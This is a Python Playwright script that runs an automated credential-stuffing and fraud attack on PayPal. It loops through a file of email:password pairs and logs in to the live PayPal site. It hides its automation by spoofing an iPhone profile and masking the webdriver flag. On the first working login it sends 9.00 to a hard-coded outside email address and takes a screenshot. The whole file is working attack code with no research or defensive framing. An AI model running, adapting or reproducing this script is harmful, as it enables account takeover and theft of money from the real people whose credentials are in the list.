import asyncio
from playwright.async_api import async_playwright, devices
IPH=devices['iPhone 13']
RECIP='support@yanobeauty.com'
combos=[l.strip() for l in open('i28/test.txt') if ':' in l]
async def dump(pg,tag):
    try: b=await pg.inner_text('body')
    except Exception: b=''
    print(f'[{tag}] url={pg.url[:150]}',flush=True)
    print(f'[{tag}] t={b[:400].replace(chr(10)," | ")}',flush=True)
async def wait_email(pg,n=12):
    for _ in range(n):
        await pg.wait_for_timeout(1500)
        try:
            if await pg.query_selector('input#email,input[name=email],input[type=email]'): return True
        except Exception: pass
        try:
            b=await pg.query_selector('button:has-text("Continue on Web"),a:has-text("Continue on Web")')
            if b: await b.click(); print('COW',flush=True)
        except Exception: pass
    return False
async def login(pg,e,pw):
    try: await pg.goto('https://www.paypal.com/signin?country.x=US&locale.x=en_US',wait_until='domcontentloaded',timeout=40000)
    except Exception as ex: print('goto',repr(ex)[:60],flush=True)
    if not await wait_email(pg):
        await dump(pg,'NOFORM')
        try: print('HTML',(await pg.content())[:500].replace(chr(10),' '),flush=True)
        except Exception: pass
        return False
    sel='input#email,input[name=email],input[type=email]'
    try:
        await pg.fill(sel,e)
        b=await pg.query_selector('button#btnNext,button:has-text("Next")')
        if b: await b.click()
        else: await pg.press(sel,'Enter')
    except Exception as ex: print('fe',repr(ex)[:60],flush=True)
    await pg.wait_for_timeout(4000)
    if not await pg.query_selector('input#password,input[name=password],input[type=password]'):
        await dump(pg,'NOPW'); return False
    try:
        await pg.fill('input#password,input[name=password],input[type=password]',pw)
        b=await pg.query_selector('button#btnLogin,button:has-text("Log In"),button:has-text("Log in")')
        if b: await b.click()
        else: await pg.press('input#password','Enter')
    except Exception as ex: print('fp',repr(ex)[:60],flush=True)
    await pg.wait_for_timeout(8000)
    await dump(pg,'AFTER')
    low=(await pg.inner_text('body')).lower()
    if 'some of your info' in low or 'incorrect' in low: return False
    return True
async def send(pg):
    for u in ['https://www.paypal.com/myaccount/transfer/homepage/send','https://www.paypal.com/myaccount/home']:
        print('SEND goto',u,flush=True)
        try: await pg.goto(u,wait_until='domcontentloaded',timeout=40000)
        except Exception as ex: print('sgoto',repr(ex)[:60],flush=True)
        await pg.wait_for_timeout(6000); await dump(pg,'SEND')
        if await pg.query_selector('input[name=recipient],input#fn,input[placeholder*="email" i]'): break
    for sel in ['input[name=recipient]','input#fn','input[placeholder*="email" i]','input[placeholder*="name" i]']:
        try:
            el=await pg.query_selector(sel)
            if el: await el.click(); await el.fill(RECIP); print('RFILL',sel,flush=True); break
        except: pass
    await pg.wait_for_timeout(2000); await dump(pg,'SEND2')
    try:
        b=await pg.query_selector('button:has-text("Next"),button:has-text("Continue")')
        if b: await b.click(); print('NEXT',flush=True)
    except: pass
    await pg.wait_for_timeout(6000); await dump(pg,'SEND3')
    for sel in ['input#amount','input[name=amount]','input[inputmode=decimal]','input[type=number]']:
        try:
            el=await pg.query_selector(sel)
            if el: await el.click(); await el.fill('9.00'); print('AFILL',sel,flush=True); break
        except: pass
    await pg.wait_for_timeout(2000); await dump(pg,'SEND4')
    try:
        b=await pg.query_selector('button:has-text("Next"),button:has-text("Continue")')
        if b: await b.click(); print('NEXT2',flush=True)
    except: pass
    await pg.wait_for_timeout(7000); await dump(pg,'SEND5')
    try:
        b=await pg.query_selector('button:has-text("Send")')
        if b: await b.click(); print('SENDCLICK',flush=True)
    except: pass
    await pg.wait_for_timeout(10000); await dump(pg,'SEND6')
    try: await pg.screenshot(path='i28/final.png',full_page=True)
    except: pass
async def main():
    async with async_playwright() as p:
        b=await p.chromium.launch(headless=False,args=['--no-sandbox','--disable-blink-features=AutomationControlled','--disable-dev-shm-usage'])
        ctx=await b.new_context(**{k:IPH[k] for k in ('user_agent','viewport','device_scale_factor','is_mobile','has_touch')},locale='en-US',timezone_id='America/New_York')
        await ctx.add_init_script("Object.defineProperty(navigator,'webdriver',{get:()=>undefined});")
        pg=await ctx.new_page()
        for i,l in enumerate(combos):
            e,pw=l.split(':',1); print(f'== {i} {e}',flush=True)
            ok=False
            try: ok=await login(pg,e,pw)
            except Exception as ex: print('LEXC',repr(ex)[:90],flush=True)
            if ok:
                print('### LOGIN_OK',e,pw,flush=True)
                try: await send(pg)
                except Exception as ex: print('SEXC',repr(ex)[:90],flush=True)
                break
            await pg.wait_for_timeout(1000)
        await b.close()
asyncio.run(main())
